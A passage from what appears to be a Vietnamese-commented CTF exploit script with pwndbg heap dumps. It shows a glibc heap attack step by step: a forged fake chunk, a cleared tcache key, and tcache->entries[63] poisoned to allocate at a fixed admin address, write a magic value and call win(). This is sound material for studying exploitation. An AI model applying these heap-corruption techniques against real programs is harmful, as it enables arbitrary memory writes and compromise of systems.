Nhưng 0x5b91cb002280 không phải chunk thật do malloc cấp phát. Nếu gọi free(0x5b91cb002290) mà tại đó không có metadata hợp lệ, glibc sẽ từ chối hoặc crash.

Nên ta tạo layout giả:

0x5b91cb002280:
    prev_size = 0
    size      = 0x21

Sau đó:

ptrs[6] = 0x5b91cb002290
delete(6)

glibc tính:

chunk_header = ptrs[6] - 0x10
              = 0x5b91cb002280

và chấp nhận nó là fake chunk size 0x20:

fastbins[0x20] = 0x5b91cb002280

Sau đó fake chunk này được nối sang tcache bằng delete(51). Cuối cùng:

create(6, 0x10)

trả về:

0x5b91cb002280
'''


update(50, b"\x00" * 0x10)
#xóa tcache key
delete(50)
#free để vào fastbins
'''
pwndbg> bins
tcachebins
0x20 [  7]: 0x5944c347d9e0 —▸ 0x5944c345c280 ◂— 0x5944c345c
0x30 [  1]: 0x5944c345c3a0 ◂— 0
0x410 [  0]: 0x21
fastbins
0x20: 0x5944c347d9d0 —▸ 0x5944c345c280 ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 100
00:0000│     0x5944b96d8060 (ptrs) —▸ 0x5944c345c2c0 ◂— 0
01:0008│     0x5944b96d8068 (ptrs+8) —▸ 0x5944c345c2e0 ◂— 0x59415709f69c
02:0010│     0x5944b96d8070 (ptrs+16) —▸ 0x5944c345c300 ◂— 0x59415709f6bc
03:0018│     0x5944b96d8078 (ptrs+24) —▸ 0x5944c345c320 ◂— 0x59415709f75c
04:0020│     0x5944b96d8080 (ptrs+32) —▸ 0x5944c345c340 ◂— 0x59415709f77c
05:0028│     0x5944b96d8088 (ptrs+40) —▸ 0x5944c345c360 ◂— 0x59415709f71c
06:0030│     0x5944b96d8090 (ptrs+48) —▸ 0x5944c345c290 ◂— 0x5944c345c
07:0038│     0x5944b96d8098 (ptrs+56) —▸ 0x5944c345c360 ◂— 0x59415709f71c
08:0040│     0x5944b96d80a0 (ptrs+64) —▸ 0x5944c345c2a0 ◂— 'aaaabaaa!'
09:0048│     0x5944b96d80a8 (ptrs+72) ◂— 0
... ↓     40 skipped
32:0190│     0x5944b96d81f0 (ptrs+400) —▸ 0x5944c347d9e0 ◂— 0x59415709f6fd   //ptr index 50
33:0198│     0x5944b96d81f8 (ptrs+408) ◂— 0
... ↓     15 skipped
43:0218│     0x5944b96d8278 (ptrs+536) —▸ 0x5944c345c3a0 ◂— 0x5944c345c
44:0220│     0x5944b96d8280 (ptrs+544) ◂— 0
... ↓     30 skipped
63:0318│     0x5944b96d8378 (ptrs+792) —▸ 0x5944c347d5d0 ◂— 0x5944c345c
pwndbg>
'''
create(50, 0x10)

'''
pwndbg> bins
tcachebins
0x20 [  6]: 0x5cbb2be00280 ◂— 0x5cbb2be00
0x30 [  1]: 0x5cbb2be003a0 ◂— 0
0x410 [  0]: 0x21
fastbins
0x20: 0x5cbb2be219d0 —▸ 0x5cbb2be00280 ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> tel &ptrs 100
00:0000│     0x5cbaf9997060 (ptrs) —▸ 0x5cbb2be002c0 ◂— 0
01:0008│     0x5cbaf9997068 (ptrs+8) —▸ 0x5cbb2be002e0 ◂— 0x5cbee052bcc0
02:0010│     0x5cbaf9997070 (ptrs+16) —▸ 0x5cbb2be00300 ◂— 0x5cbee052bce0
03:0018│     0x5cbaf9997078 (ptrs+24) —▸ 0x5cbb2be00320 ◂— 0x5cbee052bd00
04:0020│     0x5cbaf9997080 (ptrs+32) —▸ 0x5cbb2be00340 ◂— 0x5cbee052bd20
05:0028│     0x5cbaf9997088 (ptrs+40) —▸ 0x5cbb2be00360 ◂— 0x5cbee052bd40
06:0030│     0x5cbaf9997090 (ptrs+48) —▸ 0x5cbb2be00290 ◂— 0x5cbb2be00
07:0038│     0x5cbaf9997098 (ptrs+56) —▸ 0x5cbb2be00360 ◂— 0x5cbee052bd40
08:0040│     0x5cbaf99970a0 (ptrs+64) —▸ 0x5cbb2be002a0 ◂— 'aaaabaaa!'
09:0048│     0x5cbaf99970a8 (ptrs+72) ◂— 0
... ↓     40 skipped
32:0190│     0x5cbaf99971f0 (ptrs+400) —▸ 0x5cbb2be219e0 ◂— 0x5cbee052bca1
33:0198│     0x5cbaf99971f8 (ptrs+408) ◂— 0
... ↓     15 skipped
43:0218│     0x5cbaf9997278 (ptrs+536) —▸ 0x5cbb2be003a0 ◂— 0x5cbb2be00
44:0220│     0x5cbaf9997280 (ptrs+544) ◂— 0
... ↓     30 skipped
63:0318│     0x5cbaf9997378 (ptrs+792) —▸ 0x5cbb2be215d0 ◂— 0x5cbb2be00
pwndbg> c
'''
create(6, 0x10)
'''
pwndbg> bins
tcachebins
0x20 [  5]: 0x5cbb2be00
0x30 [  1]: 0x5cbb2be003a0 ◂— 0
fastbins
0x20: 0x5cbb2be219d0 —▸ 0x5cbb2be00280 ◂— 0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg>
'''
delete(99)
'''
free chunk 0x400
Nếu không free chunk 0x400 thì nó sẽ kh dùng giá trị của tcache->entries[63] mà mình đã poison
'''

update(6, flat({8: 0x1337000})) 
'''
ghi địa chỉ admin cố định vào vị trí đã overlap, tức tcache->entries[63]
Target:
tcache->entries[63] = 0x1337000
và chunk này sẽ xuất hiện ở head của bins 0x400 ở tcache
'''

# Phase 4: ghi magic và win
create(67, 0x400)
'''
Nếu counts[63] != 0 vì đã free chunk 99
create(67, 0x400)

sẽ làm:
ptrs[67] = 0x1337000

'''

update(67, p64(0xdeadbeefdeadcafe).ljust(0x400, b"\x00"))

win()

r.interactive()


```